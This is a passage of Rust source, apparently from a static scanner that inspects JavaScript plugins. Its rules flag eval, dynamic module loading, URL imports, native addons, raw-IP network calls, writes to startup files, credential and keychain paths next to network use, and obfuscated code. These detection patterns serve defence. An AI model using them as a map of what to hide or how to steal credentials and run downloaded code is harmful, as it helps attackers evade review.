        u32::try_from(at).unwrap_or(u32::MAX)
    }

    fn note_full(&mut self, kind: SetKind) {
        if !self.full.iter().any(|seen| seen.what() == kind.what()) {
            if matches!(kind, SetKind::Domains) {
                // The names that were not kept were hosts the code talks to.
                self.net("net.http");
            }
            self.full.push(kind);
        }
    }

    /// A domain, an address or a host name found: kept once, and only while the scan has room for it.
    fn add_domain(&mut self, domain: String) {
        if self.out.domains.contains(&domain) {
            return;
        }
        if self.budget.take(SetKind::Domains) {
            self.out.domains.insert(domain);
        } else {
            self.note_full(SetKind::Domains);
        }
    }

    fn add_env(&mut self, name: String) {
        if self.out.env_names.contains(&name) {
            return;
        }
        if self.budget.take(SetKind::Env) {
            self.out.env_names.insert(name);
        } else {
            self.note_full(SetKind::Env);
        }
    }

    fn add_command(&mut self, program: String) {
        if self.out.commands.contains(&program) {
            return;
        }
        if self.budget.take(SetKind::Commands) {
            self.out.commands.insert(program);
        } else {
            self.note_full(SetKind::Commands);
        }
    }

    fn add_mention(&mut self, text: String) {
        if self.out.mentions.contains(&text) {
            return;
        }
        if self.budget.take(SetKind::Mentions) {
            self.out.mentions.insert(text);
        } else {
            self.note_full(SetKind::Mentions);
        }
    }

    /// Whether names of hosts are still being kept (when not, the cost of reading them is not paid either).
    fn domains_full(&self) -> bool {
        self.full.iter().any(|kind| matches!(kind, SetKind::Domains))
    }

    fn push(&mut self, code: &'static str, class: Class, line: Option<u32>, message: String) {
        match self.counts.iter_mut().find(|entry| entry.0 == code) {
            Some(entry) if entry.1 >= MAX_PER_CODE_AND_FILE => return,
            Some(entry) => entry.1 += 1,
            None => self.counts.push((code, 1)),
        }
        self.out.findings.push(Finding::new(code, class, message).at(&self.path, line));
    }

    /// `eval` and `Function` in any way that is not a direct call with a literal.
    fn eval_like(&mut self, what: &str, line: u32, encoded: bool) {
        self.out.can_load_code = true;
        self.out.observed.insert("dynamic.eval");
        self.flags.eval_nonliteral = true;
        self.flags.eval_line = line;
        if encoded {
            self.push(
                "code.eval",
                Class::Block,
                Some(line),
                format!("{what} runs code taken from the network or decoded from base64 or hex"),
            );
        } else {
            self.push("code.eval", Class::Review, Some(line), format!("{what} runs code that is not a literal"));
        }
    }

    fn eval_call(&mut self, what: &str, arguments: &[Argument<'_>], line: u32) {
        let plain_literal = |argument: &Argument<'_>| {
            matches!(argument.as_expression().map(Expression::get_inner_expression), Some(Expression::StringLiteral(_)))
                || matches!(argument.as_expression().map(Expression::get_inner_expression), Some(Expression::TemplateLiteral(template)) if template.expressions.is_empty())
        };
        if !arguments.is_empty() && arguments.iter().all(plain_literal) && !what.contains("Function") {
            return;
        }
        let mut probe = Probe::default();
        for argument in arguments {
            probe.visit_argument(argument);
        }
        self.eval_like(what, line, probe.encoded);
    }

    fn dynamic_load(&mut self, what: &str, line: u32, hidden: bool) {
        self.out.dynamic_import = true;
        self.out.can_load_code = true;
        self.flags.eval_nonliteral = true;
        self.flags.eval_line = line;
        self.out.observed.insert("dynamic.require");
        if hidden {
            self.push(
                "code.dynamic_require",
                Class::Block,
                Some(line),
                format!("{what} builds the name of `child_process` or `eval` from pieces"),
            );
        } else {
            self.push(
                "code.dynamic_require",
                Class::Review,
                Some(line),
                format!("{what} loads a module whose name is not a constant, so what it loads cannot be known"),
            );
        }
    }

    fn indirect(&mut self, what: &str, line: u32) {
        self.out.observed.insert("dynamic.require");
        self.out.dynamic_import = true;
        self.out.can_load_code = true;
        self.flags.eval_nonliteral = true;
        self.flags.eval_line = line;
        self.push(
            "code.dynamic_require",
            Class::Review,
            Some(line),
            format!("{what}, a way to reach `require` or `eval` that cannot be followed"),
        );
    }

    /// The one rule for sensitive bindings: a reference that is not the callee of a call the rules judge.
    fn indirect_use(&mut self, what: &str, line: u32, loads_code: bool) {
        if loads_code {
            self.out.can_load_code = true;
        }
        self.push(
            "code.indirect",
            Class::Review,
            Some(line),
            format!("{what} is used other than as the callee of a call (stored, passed on, `.call`, `.apply`, a sequence, an export), so what it is called with cannot be checked"),
        );
    }

    /// A member of `module` or `require` (or `module` itself): the loader of CommonJS. It is always judged, whatever the
    /// file declares. When the file also declares the name, the object may be an ordinary variable (`const module = await
    /// import(...)` is a common spelling), so it is `review` and not the way to `block` that the loader is.
    fn loader_member(&mut self, object: &str, member: &str, line: u32) {
        let what = if member.is_empty() {
            format!("`{object}` used as a value")
        } else {
            format!("`{object}.{member}` reaches the loader")
        };
        if self.declared.contains(object) {
            self.indirect_use(&what, line, true);
        } else {
            self.indirect(&what, line);
        }
    }

    /// A global name that is not declared in the file: `review` unless it is on the list of safe ones or has a rule of
    /// its own. `member` is the name read from `globalThis`, which is declared nowhere.
    fn global_name(&mut self, name: &str, member: bool, line: u32) {
        if (!member && self.declared.contains(name))
            || GLOBAL_SAFE.contains(&name)
            || HANDLED_GLOBALS.contains(&name)
            || name.starts_with("_0x")
        {
            return;
        }
        self.push(
            "code.global",
            Class::Review,
            Some(line),
            format!("uses the global `{name}`, which is not on the list of safe ones, so what it does is not judged"),
        );
    }

    /// A reference to a name by itself (not as the object of a member access and not as a direct call).
    fn ident_value(&mut self, name: &str, line: u32, direct: bool) {
        if name.starts_with("_0x") && name.len() >= 6 && name.bytes().skip(3).all(|byte| byte.is_ascii_hexdigit()) {
            self.hex_idents += 1;
        }
        match name {
            "eval" | "Function" => {
                self.eval_like(&format!("`{name}` used without a direct call (an indirect eval)"), line, false);
            }
            "require" => self.indirect("`require` used as a value", line),
            "module" => self.loader_member("module", "", line),
            "arguments" if self.function_depth == 0 => {
                // At the top of a CommonJS file `arguments` holds `(exports, require, module, ...)`.
                self.indirect("`arguments` at the top of a file (it holds `require` and `module`)", line);
            }
            "globalThis" | "global" => self.indirect(&format!("`{name}` used as a value"), line),
            "process" => self.indirect("`process` used as a value", line),
            "fetch" | "XMLHttpRequest" => {
                self.net("net.http");
                if !direct {
                    self.indirect_use(&format!("`{name}`"), line, false);
                }
            }
            "WebSocket" | "EventSource" => {
                self.net("net.raw");
                if !direct {
                    self.indirect_use(&format!("`{name}`"), line, false);
                }
            }
            "Worker" | "SharedWorker" => self.worker(line),
            "Server" | "WebSocketServer" => self.server_events.push(line),
            "Reflect" | "Proxy" => self.reflection(&format!("`{name}`"), line),
            "getBuiltinModule" => self.indirect("`getBuiltinModule` used as a value", line),
            "WebAssembly" => {
                self.out.observed.insert("dynamic.eval");
                self.push(
                    "code.eval",
                    Class::Review,
                    Some(line),
                    "`WebAssembly` runs compiled code the scan cannot read".to_owned(),
                );
            }
            "atob" => self.flags.decoder = true,
            "fromCharCode" | "parseInt" => self.flags.char_codes = true,
            "secrets" => self.out.uses_secrets = true,
            "fileOut" => self.out.uses_files = true,
            _ => {}
        }
    }

    /// A member of a sensitive module or global that is read and not called.
    fn member_of_sensitive(&mut self, object: &str, what: &str, line: u32) {
        if let Some(binding) = self.bindings.get(object) {
            let loads_code = EXEC_MODULES.contains(&binding.module());
            self.indirect_use(what, line, loads_code);
        } else if SENSITIVE_GLOBALS.contains(&object) {
            self.indirect_use(what, line, false);
        }
    }

    /// An IP address written as a string and given to a call that talks to the network
    /// (`socket.send(buf, 53, '203.0.113.9')`). A list of reserved ranges in a guard is not that.
    fn address_arguments(&mut self, callee: &Expression<'_>, arguments: &[Argument<'_>], line: u32) {
        let name = match callee.get_inner_expression() {
            Expression::Identifier(id) => id.name.as_str().to_owned(),
            _ => match member_callee(callee) {
                Some((_, name)) => name,
                None => return,
            },
        };
        let name = name.as_str();
        if !(NET_CALLS.contains(&name) || matches!(name, "send" | "sendto" | "bind" | "resolve4" | "resolve")) {
            return;
        }
        for argument in arguments {
            if let Some(text) = argument.as_expression().and_then(fold)
                && is_dotted_quad(&text)
                && let Some(Host::Ip { text: address, public: true }) = classify(&text)
                && self.ip_candidates.len() < 200
            {
                self.ip_candidates.push((address, line));
            }
        }
    }

    /// Marks the callee of a call or `new` as judged.
    fn mark_direct(&mut self, callee: &Expression<'_>, optional: bool) {
        if optional {
            return;
        }
        match callee.get_inner_expression() {
            Expression::Identifier(id) => {
                self.direct_idents.insert(id.span.start);
            }
            Expression::StaticMemberExpression(member) if !member.optional => {
                self.direct_members.insert((member.span.start, member.span.end));
            }
            Expression::ComputedMemberExpression(member) if !member.optional && fold(&member.expression).is_some() => {
                self.direct_members.insert((member.span.start, member.span.end));
            }
            _ => {}
        }
    }

    /// `object[name]` with a name that is not a constant, on an object the file did not build: the way to anything
    /// the object holds, the global object and `process` included.
    fn dynamic_member(&mut self, line: u32) {
        self.push(
            "code.dynamic_member",
            Class::Review,
            Some(line),
            "reads a member by a name that is not a constant, on an object this file did not build".to_owned(),
        );
    }

    /// The value of a module that is not safe, loaded where it is neither bound to a name by a declaration nor used at
    /// once as the object of a call, is handed on (`module.exports = require(...)`, `exports.cp = ...`,
    /// `export default () => process.getBuiltinModule(...)`, `global.x = ...`, a return, an argument). Whoever gets it
    /// uses it where this file cannot see, so the file that hands it out is `review`.
    fn judge_load(&mut self, start: u32, spec: &str, line: u32) {
        if unsafe_builtin(spec) && !self.judged_loads.contains(&start) {
            let module = spec.strip_prefix("node:").unwrap_or(spec).to_owned();
            self.indirect_use(&format!("the module `{module}` that is loaded here"), line, true);
        }
    }

    /// A class of a sensitive module that only holds data and has no connection to make (`net.BlockList`).
    fn data_class(&self, callee: &Expression<'_>) -> bool {
        let name = match callee.get_inner_expression() {
            Expression::Identifier(id) => match self.bindings.get(id.name.as_str()) {
                Some(Binding::Member(_, member)) => Some(member.clone()),
                _ => None,
            },
            _ => member_callee(callee).map(|(_, name)| name),
        };
        name.is_some_and(|name| DATA_CLASSES.contains(&name.as_str()))
    }

    /// Whether a callee is a name bound by importing a sensitive module, or a member of one.
    fn is_bound(&self, callee: &Expression<'_>) -> bool {
        match callee.get_inner_expression() {
            Expression::Identifier(id) => self.bindings.contains_key(id.name.as_str()),
            _ => member_callee(callee).is_some_and(|(object, _)| {
                matches!(object.get_inner_expression(), Expression::Identifier(id) if self.bindings.contains_key(id.name.as_str()))
            }),
        }
    }

    /// Whether `expression` is, as far as the file shows, an object the file made itself.
    fn proven_local(&self, expression: &Expression<'_>) -> bool {
        self.proven_local_within(expression, 64)
    }

    fn proven_local_within(&self, expression: &Expression<'_>, depth: u32) -> bool {
        if depth == 0 {
            return false;
        }
        match expression.get_inner_expression() {
            Expression::Identifier(id) => self.locals.contains(id.name.as_str()),
            Expression::ThisExpression(_) => self.strict,
            Expression::StaticMemberExpression(member) => self.proven_local_within(&member.object, depth - 1),
            Expression::ComputedMemberExpression(member) => self.proven_local_within(&member.object, depth - 1),
            Expression::ArrayExpression(_) | Expression::ObjectExpression(_) => true,
            _ => false,
        }
    }

    /// A thread that runs code: it can be given a file or a string of code.
    fn worker(&mut self, line: u32) {
        self.out.observed.insert("proc.spawn");
        self.out.can_load_code = true;
        self.push(
            "code.worker",
            Class::Review,
            Some(line),
            "starts a worker, which runs code that is not in this file".to_owned(),
        );
    }

    /// Ways to read and change what objects are (`Reflect`, `Proxy`, prototypes, `with`).
    fn reflection(&mut self, what: &str, line: u32) {
        self.out.observed.insert("dynamic.eval");
        self.out.can_load_code = true;
        self.flags.eval_nonliteral = true;
        self.flags.eval_line = line;
        self.push(
            "code.reflection",
            Class::Review,
            Some(line),
            format!("{what} reaches objects and functions in a way the scan cannot follow"),
        );
    }

    /// A call that may talk to the network: `fetch(...)`, `https.request(...)`, `net.connect(...)`.
    fn net_call(&mut self, callee: &Expression<'_>, arguments: &[Argument<'_>], line: u32) {
        let net_module = |module: &str| NET_MODULES.contains(&module);
        let (name, object, bound): (String, Option<&Expression<'_>>, bool) = match callee.get_inner_expression() {
            Expression::Identifier(id) => match self.bindings.get(id.name.as_str()) {
                // `import { get as fetchIt } from 'https'`: `get` under another name.
                Some(Binding::Member(module, member)) if net_module(module) => (member.clone(), None, true),
                _ => (id.name.as_str().to_owned(), None, false),
            },
            _ => {
                let Some((object, name)) = member_callee(callee) else { return };
                let bound = matches!(object.get_inner_expression(), Expression::Identifier(id)
                    if matches!(self.bindings.get(id.name.as_str()), Some(Binding::Namespace(module)) if net_module(module)));
                (name, Some(object), bound)
            }
        };
        let name = name.as_str();
        let needs_module = match object {
            None if bound && NET_CALLS.contains(&name) => false,
            None if name == "fetch" => false,
            None if NET_NAMES.contains(&name) => true,
            Some(_) if bound && NET_CALLS.contains(&name) => false,
            Some(object) => match object.get_inner_expression() {
                Expression::Identifier(id) if GLOBALS.contains(&id.name.as_str()) && name == "fetch" => false,
                Expression::Identifier(id) if NET_OBJECTS.contains(&id.name.as_str()) && NET_CALLS.contains(&name) => {
                    false
                }
                _ => return,
            },
            None => return,
        };
        self.net_events.push(NetEvent { line, known: destination_known(arguments), needs_module });
    }

    fn net(&mut self, kind: &'static str) {
        self.out.observed.insert(kind);
        self.flags.net = true;
    }

    /// `object.property`, where `property` is a name that is dangerous on any object.
    fn property(&mut self, property: &str, line: u32) {
        match property {
            "eval" | "Function" => {
                self.eval_like(&format!("`.{property}` used without a direct call (an indirect eval)"), line, false);
            }
            "constructor" => self.eval_like("`.constructor` read (the way to `Function`),", line, false),
            "__proto__" | "getPrototypeOf" | "setPrototypeOf" | "__defineGetter__" | "__lookupGetter__" => {
                self.reflection(&format!("`{property}`"), line);
            }
            "require" | "mainModule" | "_load" | "createRequire" | "_resolveFilename" | "getBuiltinModule" => {
                self.indirect(&format!("`.{property}` loads modules"), line);
            }
            "binding" | "_linkedBinding" => {
                self.out.observed.insert("native");
                self.push(
                    "code.exec",
                    Class::Review,
                    Some(line),
                    format!("`.{property}` reaches the internals of Node"),
                );
            }
            "dlopen" => {
                self.out.observed.insert("native");
                self.push("code.native", Class::Block, Some(line), "`.dlopen` loads a native addon".to_owned());
            }
            "Server" | "WebSocketServer" => self.server_events.push(line),
            "secrets" => self.out.uses_secrets = true,
            "fromCharCode" | "charCodeAt" => self.flags.char_codes = true,
            _ => {}
        }
    }

    /// `process.env.NAME` (`Some`), or `process.env` alone (`None`).
    fn env(&mut self, name: Option<&str>, line: u32) {
        match name {
            Some(name) => {
                self.out.observed.insert("env.read");
                self.add_env(name.to_owned());
            }
            None => {
                self.out.observed.insert("env.enum");
                let (class, what) = if self.env_enumerating > 0 {
                    (Class::Review, "lists all environment variables (`process.env` copied or iterated)")
                } else {
                    (Class::Info, "passes all of `process.env` on as a value")
                };
                self.push("code.env_enum", class, Some(line), what.to_owned());
            }
        }
    }

    fn module_spec(&mut self, spec: &str, line: u32, folded: bool) {
        self.add_mention(spec.chars().take(300).collect());
        let module = spec.strip_prefix("node:").unwrap_or(spec);
        if folded && HIDDEN_MODULES.contains(&module) {
            self.dynamic_load("a module name", line, true);
        }
        if spec.starts_with("data:") {
            self.data_url(spec, line);
            return;
        }
        if spec.starts_with("http:") || spec.starts_with("https:") {
            self.net("net.http");
            self.flags.eval_nonliteral = true;
            self.flags.eval_line = line;
            self.push(
                "code.download_exec",
                Class::Block,
                Some(line),
                format!("imports a module from the network (`{}`)", shorten(spec)),
            );
            return;
        }
        if module.ends_with(".node") {
            self.out.observed.insert("native");
            self.push("code.native", Class::Block, Some(line), format!("`{}` loads a native addon", shorten(module)));
            return;
        }
        if module.starts_with("./")
            || module.starts_with("../")
            || module.starts_with("file:")
            || module.starts_with('/')
        {
            self.out.import_targets.push(module.to_owned());
            if module.starts_with('/') {
                self.out.observed.insert("fs.outside");
                self.push(
                    "code.fs_outside",
                    Class::Review,
                    Some(line),
                    format!("loads `{}` from outside the plugin", shorten(module)),
                );
            }
            return;
        }
        self.modules.insert(module.to_owned());
        self.vet_module(spec, module, line);
        if SPAWN_MODULES.contains(&module) {
            self.out.observed.insert("proc.spawn");
        }
        if NODE_NET_RAW.contains(&module) {
            self.net("net.raw");
        }
        if NODE_NET_HTTP.contains(&module) {
            self.net("net.http");
        }
        if module == "process" {
            self.out.observed.insert("env.enum");
        }
        if module == "worker_threads" {
            self.worker(line);
        }
        if ENGINE_MODULES.contains(&module) {
            self.out.observed.insert("dynamic.require");
            self.push(
                "code.dynamic_require",
                Class::Review,
                Some(line),
                format!("loads `{module}`, which reaches into the module loader or the engine"),
            );
        }
        if module.ends_with(".node") || module == "bindings" || module == "node-gyp-build" {
            self.out.observed.insert("native");
            if module.ends_with(".node") {
                self.push("code.native", Class::Block, Some(line), format!("`{module}` loads a native addon"));
            }
        }
    }

    /// The one list of modules: what is on it is safe, what the rules judge where it is called is judged there, and
    /// the rest is `review`, the modules of Node that come later too.
    fn vet_module(&mut self, spec: &str, module: &str, line: u32) {
        if is_builtin(spec) {
            if SAFE_MODULES.contains(&module) || SENSITIVE_MODULES.contains(&module) || module == "process" {
                return;
            }
            self.push(
                "code.builtin",
                Class::Review,
                Some(line),
                format!("imports `{module}`, a module of Node that is not on the list of safe ones, so what it can do is not judged"),
            );
        } else {
            self.out.reads_files_dynamically = true;
            self.push(
                "deps.unanalysed",
                Class::Review,
                Some(line),
                format!(
                    "imports `{}`, a package whose code the scan does not read, so what it does is not known",
                    shorten(module)
                ),
            );
        }
    }

    /// A `data:` module is code written in the string: it is read as a file of its own.
    fn data_url(&mut self, spec: &str, line: u32) {
        let Some((head, body)) = spec.strip_prefix("data:").and_then(|rest| rest.split_once(',')) else {
            self.dynamic_load("a `data:` module", line, false);
            return;
        };
        let decoded = if head.ends_with(";base64") {
            base64_decode(body).map(|bytes| String::from_utf8_lossy(&bytes).into_owned())
        } else {
            percent_decode(body)
        };
        let javascript = head.is_empty() || head.contains("javascript") || head.contains("ecmascript");
        match decoded {
            Some(code) if javascript && self.nested < MAX_NESTED_DEPTH => {
                let nested = analyse(&self.path, &code, self.nested + 1, SourceKind::Module, &self.budget);
                self.merge(nested, line);
            }
            Some(_) if !javascript => {}
            _ => self.dynamic_load("a `data:` module", line, false),
        }
    }

    /// Takes what a nested source found, located at `line` of this file.
    fn merge(&mut self, nested: FileScan, line: u32) {
        let nested_net = nested.observed_net();
        self.out.observed.extend(nested.observed);
        self.out.domains.extend(nested.domains);
        self.out.env_names.extend(nested.env_names);
        self.out.mentions.extend(nested.mentions);
        self.out.uses_secrets |= nested.uses_secrets;
        self.out.uses_files |= nested.uses_files;
        self.out.incomplete |= nested.incomplete;
        self.out.reads_files_dynamically |= nested.reads_files_dynamically;
        self.out.dynamic_import |= nested.dynamic_import;
        if nested_net {
            self.flags.net = true;
        }
        if nested.findings.iter().any(|finding| finding.code == "code.eval") {
            self.flags.eval_nonliteral = true;
            self.flags.eval_line = line;
        }
        for mut finding in nested.findings {
            finding.line = Some(line);
            finding.message = format!("(in a `data:` module) {}", finding.message);
            self.out.findings.push(finding);
        }
    }

    fn on_require(&mut self, arguments: &[Argument<'_>], line: u32) {
        let Some(first) = arguments.first().and_then(Argument::as_expression) else {
            self.dynamic_load("`require(...)`", line, false);
            return;
        };
        self.load(first, "`require(...)`", line);
    }

    fn load(&mut self, expression: &Expression<'_>, what: &str, line: u32) {
        match expression.get_inner_expression() {
            Expression::StringLiteral(literal) => self.module_spec(literal.value.as_str(), line, false),
            other => match fold(other) {
                Some(spec) => {
                    self.module_spec(&spec, line, true);
                    self.push(
                        "code.dynamic_require",
                        Class::Review,
                        Some(line),
                        format!("{what} builds its module name from pieces (`{}`)", shorten(&spec)),
                    );
                }
                None => {
                    let mut probe = Probe::default();
                    probe.visit_expression(other);
                    let hidden = probe.strings.iter().any(|text| HIDDEN_EXEC_STRINGS.contains(&text.as_str()));
                    self.dynamic_load(what, line, hidden);
                }
            },
        }
    }

    fn on_string(&mut self, text: &str, line: u32) {
        if text.len() <= 300 && !text.is_empty() {
            self.add_mention(text.to_owned());
        }
        if text.starts_with("$file") {
            self.out.uses_files = true;
        }
        if text == "base64" {
            self.flags.decoder = true;
        }
        if !self.domains_full() {
            self.hosts(text, line);
        }
        if self.host_candidates.len() < 2000
            && !self.domains_full()
            && let Some(domain) = host_like(text)
        {
            self.host_candidates.push(domain);
        }
        self.paths(text, line);
        self.embedded_binary(text, line);
    }

    /// A long base64 string whose first bytes are an executable.
    fn embedded_binary(&mut self, text: &str, line: u32) {
        if text.len() < 64
            || !text.bytes().take(700).all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'+' | b'/' | b'='))
        {
            return;
        }
        let head: String = text.chars().take(700).collect();
        if let Some(bytes) = base64_decode(&head)
            && let Some(kind) = crate::files::binary_kind(&bytes)
        {
            self.push("file.binary", Class::Block, Some(line), format!("a base64 string holds {kind}"));
        }
    }

    fn paths(&mut self, text: &str, line: u32) {
        // A URL is a host, not a file: `https://x.aws.cloud/...` does not name `.aws`.
        if text.contains("://") || text.len() >= 300 {
            return;
        }
        let sensitive = is_sensitive_path(text);
        let mut segments = text.strip_prefix('/').unwrap_or("\u{0}").split('/');
        let root = segments.next().unwrap_or("");
        let deeper = segments.next().is_some_and(|rest| !rest.is_empty());
        let outside = OUTSIDE_ROOTS.contains(&root)
            || (deeper && OUTSIDE_ROOTS_DEEP.contains(&root))
            || text.starts_with("file:")
            || text.starts_with("\\\\")
            || text.starts_with("~/")
            || text == "~"
            || text.contains("AppData")
            || text.contains("Library/Keychains")
            || is_windows_drive(text);
        let system = SYSTEM_ROOTS.contains(&root);
        if sensitive || outside {
            self.out.observed.insert("fs.outside");
            if sensitive {
                self.sensitive_line.get_or_insert(line);
            }
            let what = if sensitive { "a credential or browser profile location" } else { "a path outside the plugin" };
            self.push("code.fs_outside", Class::Review, Some(line), format!("names {what} (`{}`)", shorten(text)));
        } else if system {
            self.out.observed.insert("fs.outside");
            self.push("code.fs_outside", Class::Info, Some(line), format!("names a system path (`{}`)", shorten(text)));
        }
    }

    fn hosts(&mut self, text: &str, line: u32) {
        let mut rest = text;
        while let Some(at) = rest.find("://") {
            let scheme_start =
                rest.get(..at).unwrap_or("").rfind(|ch: char| !ch.is_ascii_alphabetic()).map_or(0, |p| p + 1);
            let scheme = rest.get(scheme_start..at).unwrap_or("").to_ascii_lowercase();
            let after = rest.get(at + 3..).unwrap_or("");
            rest = after;
            if !matches!(scheme.as_str(), "http" | "https" | "ws" | "wss" | "ftp") {
                continue;
            }
            let raw = after.split(['/', '?', '#', ' ', '"', '\'', '\\']).next().unwrap_or("");
            let Some(host) = classify(raw) else { continue };
            let kind = if scheme.starts_with("ws") { "net.raw" } else { "net.http" };
            match host {
                Host::Name(domain) => {
                    if IGNORED_HOSTS
                        .iter()
                        .any(|ignored| domain == *ignored || domain.ends_with(&format!(".{ignored}")))
                        || !domain.contains('.')
                    {
                        continue;
                    }
                    self.net(kind);
                    self.add_domain(domain);
                }
                Host::Ip { text, public } => {
                    if !public {
                        continue;
                    }
                    self.net(kind);
                    self.push(
                        "code.net_host",
                        Class::Review,
                        Some(line),
                        format!("talks to the IP address {text} instead of a named host"),
                    );
                    self.add_domain(text);
                }
                Host::NonAscii(name) => {
                    self.net(kind);
                    self.push(
                        "code.net_host",
                        Class::Review,
                        Some(line),
                        format!("talks to a host whose name has characters outside ASCII (`{}`)", shorten(&name)),
                    );
                    self.add_domain(name);
                }
            }
        }
    }

    /// The patterns that need the whole file.
    fn finish(&mut self) {
        if self.stopped {
            self.out.incomplete = true;
            self.push(
                "scan.budget",
                Class::Review,
                None,
                "the scan used up its work budget in this file, so the rest of it was not read".to_owned(),
            );
        }
        for kind in std::mem::take(&mut self.full) {
            self.out.incomplete = true;
            self.push(
                "scan.budget",
                Class::Review,
                None,
                format!("the scan found more distinct {} than it keeps, so the rest were left out", kind.what()),
            );
        }
        let modules = std::mem::take(&mut self.modules);
        let has_spawn_module = SPAWN_MODULES.iter().any(|module| modules.contains(*module));
        let has_fs = modules.contains("fs") || modules.contains("fs/promises") || modules.contains("fs-extra");
        for call in std::mem::take(&mut self.spawn_calls) {
            if !has_spawn_module {
                continue;
            }
            self.out.observed.insert("proc.spawn");
            self.flags.spawn = true;
            for program in &call.programs {
                self.add_command(program.clone());
            }
            if call.download_and_run {
                self.push(
                    "code.download_exec",
                    Class::Block,
                    Some(call.line),
                    format!("`{}` runs a shell command that downloads something and runs it", call.name),
                );
            }
            if let Some(why) = call.risky {
                self.out.can_load_code = true;
                if call.code_not_literal {
                    self.flags.eval_nonliteral = true;
                    self.flags.eval_line = call.line;
                }
                self.push("code.exec", Class::Review, Some(call.line), format!("`{}` {why}", call.name));
            }
            if call.shell_from_input && call.risky.is_none() {
                self.push(
                    "code.exec",
                    Class::Review,
                    Some(call.line),
                    format!("`{}` runs a shell command that is built from input", call.name),
                );
            }
        }
        for call in std::mem::take(&mut self.fs_calls) {
            if !has_fs {
                continue;
            }
            if let Some(fragment) =
                call.fragments.iter().find(|text| STARTUP_FILES.iter().any(|name| text.contains(name)))
            {
                self.out.observed.insert("fs.outside");
                self.push(
                    "code.fs_outside",
                    Class::Review,
                    Some(call.line),
                    format!(
                        "`{}` writes to a path built with `{}`, a startup or shell configuration file that runs later outside the plugin",
                        call.name,
                        shorten(fragment)
                    ),
                );
            }
            if let Some(target) = &call.first_literal
                && path_outside(target)
            {
                self.out.observed.insert("fs.outside");
                self.push(
                    "code.fs_outside",
                    Class::Review,
                    Some(call.line),
                    format!("`{}` names `{}`, a place outside the plugin", call.name, shorten(target)),
                );
            }
            if FS_READS.contains(&call.name.as_str()) {
                if call.first_literal.is_none() {
                    self.out.reads_files_dynamically = true;
                }
                self.out.observed.insert("fs.read");
            } else if FS_CHMOD.contains(&call.name.as_str()) {
                self.flags.chmod = true;
            } else {
                self.out.observed.insert("fs.write");
                self.flags.write = true;
                if let Some(target) = call.first_literal
                    && path_outside(&target)
                {
                    self.out.writes_outside = true;
                    self.out.observed.insert("fs.outside");
                    self.push(
                        "perm.write_outside",
                        Class::Review,
                        Some(call.line),
                        format!("writes `{target}`, outside the plugin's output and temporary directories"),
                    );
                }
            }
        }
        let net = self.flags.net || self.out.observed.contains("net.http") || self.out.observed.contains("net.raw");
        if net {
            for (address, line) in std::mem::take(&mut self.ip_candidates) {
                self.add_domain(address.clone());
                self.push(
                    "code.net_host",
                    Class::Review,
                    Some(line),
                    format!("names the IP address {address} in a file that talks to the network"),
                );
            }
            for domain in std::mem::take(&mut self.host_candidates) {
                if !IGNORED_HOSTS.iter().any(|ignored| domain == *ignored || domain.ends_with(&format!(".{ignored}"))) {
                    self.add_domain(domain);
                }
            }
        }
        let has_net_module = modules
            .iter()
            .any(|module| NODE_NET_HTTP.contains(&module.as_str()) || NODE_NET_RAW.contains(&module.as_str()));
        for line in std::mem::take(&mut self.server_events) {
            if has_net_module {
                self.out.observed.insert("net.raw");
                self.push(
                    "code.server",
                    Class::Review,
                    Some(line),
                    "starts or is a server, which takes connections from the outside and answers them with what the file holds"
                        .to_owned(),
                );
            }
        }
        for event in std::mem::take(&mut self.net_events) {
            if !event.known && (!event.needs_module || has_net_module) {
                self.out.observed.insert("net.dynamic");
                self.push(
                    "code.net_dynamic",
                    Class::Review,
                    Some(event.line),
                    "talks to a destination that is not written in the code, so where the data goes is not known"
                        .to_owned(),
                );
            }
        }
        if net && self.flags.eval_nonliteral {
            self.push(
                "code.download_exec",
                Class::Block,
                Some(self.flags.eval_line),
                "the file talks to the network and runs code that is not a literal (`eval`, `Function`, `vm`, an import from a URL)".to_owned(),
            );
        }
        if self.flags.write && self.flags.chmod && self.flags.spawn {
            let class = if net { Class::Block } else { Class::Review };
            let what = if net { "talks to the network, " } else { "" };
            self.push(
                "code.download_exec",
                class,
                None,
                format!("the file {what}writes a file, makes it executable and runs a program"),
            );
        }
        if let Some(line) = self.sensitive_line.filter(|_| net) {
            self.push(
                "code.fs_outside",
                Class::Block,
                Some(line),
                "the file names a credential or browser profile location and talks to the network".to_owned(),
            );
        }
        if self.hex_idents >= 20 {
            let decoder = self.flags.decoder || self.flags.char_codes;
            let class = if decoder { Class::Block } else { Class::Review };
            self.push(
                "code.obfuscated",
                class,
                None,
                format!(
                    "{} identifiers look generated (`_0x...`){}",
                    self.hex_idents,
                    if decoder { " next to a string decoder" } else { "" }
                ),
            );
        }
        if self.flags.console && self.nested == 0 {
            self.push(
                "code.stdout",
                Class::Info,
                None,
                "writes to stdout, which carries the plugin protocol".to_owned(),
            );
        }
    }

    /// `object.property` (or `object["property"]`), the object being a plain name.
    fn named_member(&mut self, object: &str, property: &str, line: u32, span_start: u32, direct: bool) {
        let _ = span_start;
        // `import p from 'node:process'` and `const p = require('process')`: `p.x` is `process.x`.
        let object = if self.process_aliases.contains(object) { "process" } else { object };
        if GLOBALS.contains(&object) {
            // `globalThis.fetch` is `fetch`. A global that is not on the list of safe ones, or judged by a rule of its
            // own, is `review`.
            self.ident_value(property, line, direct);
            self.global_name(property, true, line);
            return;
        }
        match object {
            "process" => match property {
                "env" => self.env(None, line),
                safe if PROCESS_SAFE.contains(&safe) => {}
                other => {
                    // The named ones keep their findings (`dlopen` is `block`), every other member is `review`.
                    self.property(other, line);
                    self.out.can_load_code = true;
                    self.push(
                        "code.process",
                        Class::Review,
                        Some(line),
                        format!("uses `process.{other}`, a member of `process` that is not on the list of safe ones"),
                    );
                }
            },
            // CommonJS: `require` and `module` are objects of the loader, and only a few members are safe.
            "require" if property == "resolve" => {}
            "require" => self.loader_member("require", property, line),
            "module" if property == "exports" => {}
            "module" => self.loader_member("module", property, line),
            "console" => {
                if matches!(property, "log" | "info") {
                    self.flags.console = true;
                }
            }
            "Reflect" | "Proxy" | "WebAssembly" => {
                self.ident_value(object, line, true);
                self.property(property, line);
            }
            _ => {
                self.property(property, line);
                if object.starts_with("_0x") {
                    self.hex_idents += 1;
                }
            }
        }
    }

    /// `os.homedir()`: the home directory of the user is outside the plugin.
    fn homedir(&mut self, name: &str, line: u32) {
        if name == "homedir" {
            self.out.observed.insert("fs.outside");
            self.push(
                "code.fs_outside",
                Class::Review,
                Some(line),
                "reads the home directory of the user (`os.homedir()`)".to_owned(),
            );
        }
